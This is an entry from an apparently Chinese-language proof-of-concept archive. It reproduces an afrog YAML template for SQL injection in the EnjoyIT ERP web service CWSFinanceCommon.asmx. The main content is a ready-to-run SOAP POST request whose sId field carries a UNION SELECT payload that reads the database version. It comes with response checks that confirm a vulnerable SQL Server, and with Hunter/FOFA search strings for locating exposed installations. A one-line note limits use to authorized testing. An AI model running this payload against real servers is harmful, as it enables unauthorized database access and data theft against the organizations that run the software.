---
title: 'enjoyit-erp-cwsfinancecommon-asmx-sqli: 昂捷 ERP CWSFinanceCommon.asmx SQl注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: enjoyit-erp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoyit-erp-cwsfinancecommon-asmx-sqli.yaml
biupoc_url: https://poc.biu.life/ti/HVjhEumk6mTe4-D0sZkZ4nnSiW-xX2UdhjWj8-wj8Z4g21bY3ewVuVFIUpsqkdVbqOStrToy7DjkEbyrL6In3JL3B-7mqlPViP1YXAdJhJXQy1afdGiOS8dUOW2a1XuWWC0
references:
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%98%82%E6%8D%B7ERP%20WebService%E6%8E%A5%E5%8F%A3%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(QVD-2023-45071).md
- https://cn-sec.com/archives/2235279.html
- https://mrxn.net/jswz/enjoyrmis-ws-pos-cwsoa-sId-sqli.html
- https://ddpoc.com/DVB-2025-8896.html
- https://mrxn.net/jswz/enjoyrmis-ws-reporttool-cwsqry-stablename-sqli.html
- https://mrxn.net/jswz/enjoyrmis-ws-approve-cwsapprove-sqli.html
- https://www.ddpoc.com/DVB-2023-5514.html
- https://cn-sec.com/archives/2229049.html
---

# enjoyit-erp-cwsfinancecommon-asmx-sqli: 昂捷 ERP CWSFinanceCommon.asmx SQl注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HVjhEumk6mTe4-D0sZkZ4nnSiW-xX2UdhjWj8-wj8Z4g21bY3ewVuVFIUpsqkdVbqOStrToy7DjkEbyrL6In3JL3B-7mqlPViP1YXAdJhJXQy1afdGiOS8dUOW2a1XuWWC0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：enjoyit-erp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hunter: web.body="CheckSilverlightInstalled"fofa: body="CheckSilverlightInstalled"

## PoC

```yaml
id: enjoyit-erp-cwsfinancecommon-asmx-sqli

info:
  name: 昂捷 ERP CWSFinanceCommon.asmx SQl注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    Hunter: web.body="CheckSilverlightInstalled"
    fofa: body="CheckSilverlightInstalled"
  reference:
    - https://mp.weixin.qq.com/s/r-m73kfEOgq93LP1t0fXoA
  tags: enjoyit,sqli
  created: 2024/01/08

rules:
  r0:
    request:
      method: POST
      path: /EnjoyRMIS_WS/WS/APS/CWSFinanceCommon.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
        <soap:Body>
        <GetOSpById xmlns="http://tempuri.org/">
        <sId>string' UNION SELECT NULL,NULL,NULL,NULL,(select @@version),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- YQmj</sId>
        </GetOSpById>
        </soap:Body>
        </soap:Envelope>
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b'<c_store_id>') && 
      response.body.ibcontains(b'<NewDataSet') && 
      response.body.ibcontains(b'sql server')
expression: r0()
```

独立文件：[`pocs/2025/2025_enjoyit-erp-cwsfinancecommon-asmx-sqli-昂捷-erp-cwsfinancecommon-asmx-sql注入.yaml`](../../pocs/2025/2025_enjoyit-erp-cwsfinancecommon-asmx-sqli-昂捷-erp-cwsfinancecommon-asmx-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoyit-erp-cwsfinancecommon-asmx-sqli.yaml
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%98%82%E6%8D%B7ERP%20WebService%E6%8E%A5%E5%8F%A3%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(QVD-2023-45071).md
- https://cn-sec.com/archives/2235279.html
- https://mrxn.net/jswz/enjoyrmis-ws-pos-cwsoa-sId-sqli.html
- https://ddpoc.com/DVB-2025-8896.html
- https://mrxn.net/jswz/enjoyrmis-ws-reporttool-cwsqry-stablename-sqli.html
- https://mrxn.net/jswz/enjoyrmis-ws-approve-cwsapprove-sqli.html
- https://www.ddpoc.com/DVB-2023-5514.html
- https://cn-sec.com/archives/2229049.html
